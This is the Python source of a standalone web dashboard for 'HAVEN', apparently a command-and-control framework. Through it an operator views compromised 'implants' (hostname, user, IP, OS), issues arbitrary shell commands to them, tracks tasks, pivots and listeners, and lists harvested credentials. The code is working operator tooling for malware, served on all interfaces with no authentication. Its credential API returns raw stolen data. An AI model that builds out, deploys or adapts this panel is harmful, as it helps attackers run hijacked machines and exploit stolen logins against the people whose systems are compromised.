#!/usr/bin/env python3
"""
Standalone Dashboard — Works independently of HAVEN's event loop
"""

import json
import sys
import os
from http.server import HTTPServer, BaseHTTPRequestHandler
from urllib.parse import parse_qs, urlparse

# Add current directory to path
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

# Import HAVEN modules (these work without the event loop)
from core.server import manager, db, pivot_manager


class DashboardHandler(BaseHTTPRequestHandler):
    """Simple HTTP handler for the dashboard"""
    
    def do_GET(self):
        parsed = urlparse(self.path)
        path = parsed.path
        
        if path == "/" or path == "/dashboard":
            self._serve_html()
        elif path == "/api/implants":
            self._serve_implants()
        elif path == "/api/stats":
            self._serve_stats()
        elif path == "/api/tasks":
            self._serve_tasks()
        elif path == "/api/credentials":
            self._serve_credentials()
        elif path == "/api/listeners":
            self._serve_listeners()
        else:
            self._serve_404()
    
    def do_POST(self):
        parsed = urlparse(self.path)
        path = parsed.path
        
        if path == "/api/task":
            self._handle_task()
        else:
            self._serve_404()
    
    def _serve_html(self):
        """Serve the dashboard HTML"""
        html = '''
<!DOCTYPE html>
<html>
<head>
    <title>HAVEN Dashboard</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { font-family: 'Segoe UI', Arial, sans-serif; background: #0a0a12; color: #e0e0e0; padding: 20px; }
        h1 { color: #00ff88; font-weight: 300; border-bottom: 2px solid #00ff88; padding-bottom: 10px; margin-bottom: 20px; }
        .stats { display: grid; grid-template-columns: repeat(auto-fit, minmax(150px, 1fr)); gap: 15px; margin-bottom: 25px; }
        .stat-box { background: #16161f; padding: 20px; border-radius: 8px; border: 1px solid #2a2a3a; text-align: center; }
        .stat-box .number { font-size: 28px; color: #00ff88; font-weight: bold; }
        .stat-box .label { font-size: 12px; color: #888; text-transform: uppercase; margin-top: 5px; }
        .stat-box.warning .number { color: #ffaa00; }
        .stat-box.danger .number { color: #ff4444; }
        table { width: 100%; border-collapse: collapse; background: #16161f; border-radius: 8px; overflow: hidden; }
        th { background: #1a1a2e; color: #00ff88; padding: 12px 15px; text-align: left; font-weight: 400; }
        td { padding: 10px 15px; border-bottom: 1px solid #1a1a2e; }
        tr:hover td { background: #1a1a2e; }
        .status-active { color: #00cc88; }
        .status-killed { color: #ff4444; }
        .status-lost { color: #ffaa00; }
        .badge { display: inline-block; padding: 2px 10px; border-radius: 12px; font-size: 12px; background: #00ff88; color: #0a0a12; }
        .btn { background: #00ff88; color: #0a0a12; border: none; padding: 8px 20px; border-radius: 4px; cursor: pointer; }
        .btn:hover { background: #00cc77; }
        .refresh { margin-bottom: 15px; }
        .terminal { background: #0a0a12; padding: 15px; border-radius: 6px; font-family: 'Consolas', monospace; font-size: 13px; color: #00ff88; min-height: 100px; margin-top: 15px; overflow-y: auto; max-height: 200px; }
        .terminal .log-time { color: #666; }
        .terminal .log-info { color: #4fc3f7; }
        .terminal .log-success { color: #00ff88; }
        .terminal .log-error { color: #ff4444; }
        .loading { text-align: center; padding: 40px; color: #666; }
        .flex { display: flex; gap: 10px; align-items: center; flex-wrap: wrap; }
        #last-updated { color: #666; font-size: 12px; }
        input[type="text"], select { background: #0a0a12; border: 1px solid #1a1a2a; color: #e0e0e0; padding: 8px 12px; border-radius: 4px; flex: 1; min-width: 200px; font-family: 'Consolas', monospace; }
        input[type="text"]:focus, select:focus { outline: none; border-color: #00ff88; }
        .card { background: #16161f; border-radius: 8px; border: 1px solid #2a2a3a; padding: 20px; margin-bottom: 20px; }
        .card-header { display: flex; justify-content: space-between; align-items: center; margin-bottom: 15px; border-bottom: 1px solid #1a1a2a; padding-bottom: 10px; }
        .card-header h2 { font-weight: 400; font-size: 18px; }
        .command-row { display: flex; gap: 8px; flex-wrap: wrap; margin-bottom: 10px; }
        .command-row .btn-sm { padding: 4px 12px; font-size: 12px; background: #1a1a2a; color: #e0e0e0; border: none; border-radius: 4px; cursor: pointer; }
        .command-row .btn-sm:hover { background: #2a2a3a; }
        .command-row .btn-sm.danger { color: #ff4444; }
        .command-row .btn-sm.danger:hover { background: #2a1a1a; }
    </style>
</head>
<body>
    <h1>⚡ HAVEN Dashboard</h1>
    
    <div class="refresh flex">
        <button class="btn" onclick="refreshData()">⟳ Refresh</button>
        <span id="last-updated">Last updated: loading...</span>
    </div>
    
    <div class="stats" id="stats">
        <div class="stat-box"><div class="number" id="stat-total">-</div><div class="label">Total Implants</div></div>
        <div class="stat-box"><div class="number" id="stat-active">-</div><div class="label">Active</div></div>
        <div class="stat-box warning"><div class="number" id="stat-tasks">-</div><div class="label">Tasks</div></div>
        <div class="stat-box danger"><div class="number" id="stat-creds">-</div><div class="label">Credentials</div></div>
    </div>
    
    <div class="card">
        <div class="card-header">
            <h2>🖥️ Implants</h2>
            <span class="badge" id="implant-count">0</span>
        </div>
        <div id="implant-container"><div class="loading">Loading implants...</div></div>
    </div>
    
    <div class="card">
        <div class="card-header">
            <h2>📋 Recent Tasks</h2>
            <span class="badge" id="task-count">0</span>
        </div>
        <div id="task-container"><div class="loading">Loading tasks...</div></div>
    </div>
    
    <div class="card">
        <div class="card-header">
            <h2>🔑 Credentials</h2>
            <span class="badge" id="cred-count">0</span>
        </div>
        <div id="cred-container"><div class="loading">Loading credentials...</div></div>
    </div>
    
    <div class="card">
        <div class="card-header">
            <h2>⌨️ Quick Command</h2>
            <span class="badge">Execute</span>
        </div>
        <div style="display: flex; gap: 10px; flex-wrap: wrap;">
            <select id="cmd-implant" style="min-width:150px;">
                <option value="">Select implant...</option>
            </select>
            <input type="text" id="cmd-command" placeholder="command (e.g. whoami)" style="flex:1;min-width:200px;">
            <button class="btn" onclick="executeCommand()">Execute</button>
        </div>
        <div id="cmd-result" style="margin-top:10px;color:#888;font-size:13px;"></div>
    </div>
    
    <div class="card">
        <div class="card-header">
            <h2>📜 Logs</h2>
            <span class="badge">Activity</span>
        </div>
        <div class="terminal" id="logs">
            <div class="log-info">[HAVEN] Dashboard ready</div>
        </div>
    </div>
    
    <script>
        function addLog(message, type = 'info') {
            const container = document.getElementById('logs');
            const time = new Date().toLocaleTimeString();
            const entry = document.createElement('div');
            entry.className = 'log-' + type;
            entry.innerHTML = '<span class="log-time">[' + time + ']</span> ' + message;
            container.appendChild(entry);
            container.scrollTop = container.scrollHeight;
            if (container.children.length > 50) {
                container.removeChild(container.firstChild);
            }
        }
        
        async function fetchData(endpoint) {
            try {
                const response = await fetch('/api/' + endpoint);
                if (!response.ok) throw new Error('HTTP ' + response.status);
                return await response.json();
            } catch (e) {
                addLog('Failed to fetch /api/' + endpoint + ': ' + e.message, 'error');
                return null;
            }
        }
        
        async function refreshData() {
            addLog('Refreshing data...', 'info');
            
            const [implants, stats, tasks, credentials] = await Promise.all([
                fetchData('implants'),
                fetchData('stats'),
                fetchData('tasks'),
                fetchData('credentials')
            ]);
            
            if (implants) updateImplants(implants);
            if (stats) updateStats(stats);
            if (tasks) updateTasks(tasks);
            if (credentials) updateCredentials(credentials);
            
            document.getElementById('last-updated').textContent = 'Last updated: ' + new Date().toLocaleString();
            addLog('Data updated', 'success');
        }
        
        function updateStats(stats) {
            document.getElementById('stat-total').textContent = stats.total_implants || 0;
            document.getElementById('stat-active').textContent = stats.active_implants || 0;
            document.getElementById('stat-tasks').textContent = stats.total_tasks || 0;
            document.getElementById('stat-creds').textContent = stats.total_credentials || 0;
        }
        
        function updateImplants(implants) {
            const container = document.getElementById('implant-container');
            document.getElementById('implant-count').textContent = implants.length;
            
            if (implants.length === 0) {
                container.innerHTML = '<div style="padding:20px;color:#666;">No implants connected.</div>';
                return;
            }
            
            let html = '<table><thead><tr><th>ID</th><th>Hostname</th><th>Username</th><th>IP</th><th>OS</th><th>Status</th><th>Sleep</th></tr></thead><tbody>';
            implants.forEach(i => {
                const statusClass = 'status-' + (i.status || 'lost');
                html += '<tr><td><code>' + (i.id || '').slice(0,8) + '</code></td><td>' + (i.hostname || 'N/A') + '</td><td>' + (i.username || 'N/A') + '</td><td>' + (i.ip || 'N/A') + '</td><td>' + (i.os || i.platform || 'N/A') + '</td><td><span class="' + statusClass + '">' + (i.status || 'unknown') + '</span></td><td>' + (i.sleep || '?') + 's</td></tr>';
            });
            html += '</tbody></table>';
            container.innerHTML = html;
            
            // Update implant dropdown
            const select = document.getElementById('cmd-implant');
            select.innerHTML = '<option value="">Select implant...</option>';
            implants.forEach(i => {
                if (i.status === 'active') {
                    const option = document.createElement('option');
                    option.value = i.id;
                    option.textContent = (i.hostname || i.id || '').slice(0, 20);
                    select.appendChild(option);
                }
            });
        }
        
        function updateTasks(tasks) {
            const container = document.getElementById('task-container');
            document.getElementById('task-count').textContent = tasks ? tasks.length : 0;
            
            if (!tasks || tasks.length === 0) {
                container.innerHTML = '<div style="padding:20px;color:#666;">No tasks.</div>';
                return;
            }
            
            const recent = tasks.slice(0, 20);
            let html = '<table><thead><tr><th>ID</th><th>Implant</th><th>Command</th><th>Status</th><th>Time</th></tr></thead><tbody>';
            recent.forEach(t => {
                const statusClass = 'status-' + (t.status || 'pending');
                html += '<tr><td>' + (t.id || 'N/A') + '</td><td><code>' + ((t.implant_id || '').slice(0,8)) + '</code></td><td style="font-family:monospace;font-size:12px;">' + ((t.command || 'N/A').slice(0,40)) + '</td><td><span class="' + statusClass + '">' + (t.status || 'pending') + '</span></td><td>' + (t.issued ? new Date(t.issued).toLocaleTimeString() : 'N/A') + '</td></tr>';
            });
            html += '</tbody></table>';
            container.innerHTML = html;
        }
        
        function updateCredentials(creds) {
            const container = document.getElementById('cred-container');
            document.getElementById('cred-count').textContent = creds ? creds.length : 0;
            
            if (!creds || creds.length === 0) {
                container.innerHTML = '<div style="padding:20px;color:#666;">No credentials harvested.</div>';
                return;
            }
            
            const recent = creds.slice(0, 20);
            let html = '<table><thead><tr><th>Username</th><th>Password</th><th>Domain</th><th>Source</th></tr></thead><tbody>';
            recent.forEach(c => {
                html += '<tr><td>' + (c.username || 'N/A') + '</td><td>' + (c.password ? '****' : c.hash ? '[HASH]' : 'N/A') + '</td><td>' + (c.domain || 'N/A') + '</td><td><span class="badge">' + (c.source || 'unknown') + '</span></td></tr>';
            });
            html += '</tbody></table>';
            container.innerHTML = html;
        }
        
        async function executeCommand() {
            const implantId = document.getElementById('cmd-implant').value;
            const command = document.getElementById('cmd-command').value.trim();
            const resultDiv = document.getElementById('cmd-result');
            
            if (!implantId) {
                resultDiv.textContent = '❌ Please select an implant';
                resultDiv.style.color = '#ff4444';
                return;
            }
            if (!command) {
                resultDiv.textContent = '❌ Please enter a command';
                resultDiv.style.color = '#ff4444';
                return;
            }
            
            resultDiv.textContent = '⏳ Sending command...';
            resultDiv.style.color = '#ffaa00';
            
            try {
                const response = await fetch('/api/task', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ implant_id: implantId, command: command })
                });
                const data = await response.json();
                if (data.status === 'ok') {
                    resultDiv.textContent = '✅ Task ' + data.task_id + ' issued: ' + command;
                    resultDiv.style.color = '#00ff88';
                    addLog('Command "' + command + '" sent to ' + implantId.slice(0,8), 'success');
                    setTimeout(refreshData, 2000);
                } else {
                    resultDiv.textContent = '❌ Failed: ' + (data.message || 'Unknown error');
                    resultDiv.style.color = '#ff4444';
                }
            } catch (e) {
                resultDiv.textContent = '❌ Error: ' + e.message;
                resultDiv.style.color = '#ff4444';
            }
        }
        
        // Auto-refresh every 5 seconds
        refreshData();
        setInterval(refreshData, 5000);
        
        // Enter key for command input
        document.getElementById('cmd-command').addEventListener('keydown', function(e) {
            if (e.key === 'Enter') executeCommand();
        });
    </script>
</body>
</html>
        '''
        self.send_response(200)
        self.send_header("Content-type", "text/html")
        self.end_headers()
        self.wfile.write(html.encode())
    
    def _serve_json(self, data):
        self.send_response(200)
        self.send_header("Content-type", "application/json")
        self.send_header("Access-Control-Allow-Origin", "*")
        self.end_headers()
        self.wfile.write(json.dumps(data).encode())
    
    def _serve_implants(self):
        implants = manager.list()
        self._serve_json(implants)
    
    def _serve_stats(self):
        implants = manager.list()
        tasks = manager.get_all_tasks(1000)
        credentials = manager.get_credentials()
        pivots = pivot_manager.list_pivots()
        
        stats = {
            "total_implants": len(implants),
            "active_implants": len([i for i in implants if i.get("status") == "active"]),
            "killed_implants": len([i for i in implants if i.get("status") == "killed"]),
            "lost_implants": len([i for i in implants if i.get("status") == "lost"]),
            "total_tasks": len(tasks),
            "completed_tasks": len([t for t in tasks if t.get("status") == "completed"]),
            "pending_tasks": len([t for t in tasks if t.get("status") == "pending"]),
            "failed_tasks": len([t for t in tasks if t.get("status") == "failed"]),
            "total_credentials": len(credentials),
            "active_pivots": len([p for p in pivots if p.get("status") == "active"])
        }
        self._serve_json(stats)
    
    def _serve_tasks(self):
        tasks = manager.get_all_tasks(100)
        self._serve_json(tasks)
    
    def _serve_credentials(self):
        creds = manager.get_credentials()
        self._serve_json(creds)
    
    def _serve_listeners(self):
        result = db.query("SELECT name, protocol, host, port, active FROM listeners")
        listeners = [{"name": r[0], "protocol": r[1], "host": r[2], "port": r[3], "active": bool(r[4])} for r in result]
        self._serve_json(listeners)
    
    def _handle_task(self):
        try:
            content_length = int(self.headers.get('Content-Length', 0))
            body = self.rfile.read(content_length).decode()
            data = json.loads(body)
            
            implant_id = data.get("implant_id")
            command = data.get("command")
            
            if not implant_id or not command:
                self._serve_json({"status": "error", "message": "Missing implant_id or command"})
                return
            
            task_id = manager.add_task(implant_id, command)
            if task_id:
                self._serve_json({"status": "ok", "task_id": task_id})
            else:
                self._serve_json({"status": "error", "message": "Implant not found"})
        except Exception as e:
            self._serve_json({"status": "error", "message": str(e)})
    
    def _serve_404(self):
        self.send_response(404)
        self.send_header("Content-type", "text/plain")
        self.end_headers()
        self.wfile.write(b"Not Found")
    
    def log_message(self, format, *args):
        pass  # Silence logs


def main():
    port = 8080
    server = HTTPServer(("0.0.0.0", port), DashboardHandler)
    print(f"\n╔══════════════════════════════════════════════════════════════╗")
    print(f"║   HAVEN Dashboard — Standalone Mode                         ║")
    print(f"║   Running on: http://localhost:{port}                       ║")
    print(f"║   Press Ctrl+C to stop                                      ║")
    print(f"╚══════════════════════════════════════════════════════════════╝\n")
    
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\n[!] Shutting down dashboard...")
        server.shutdown()


if __name__ == "__main__":
    main()
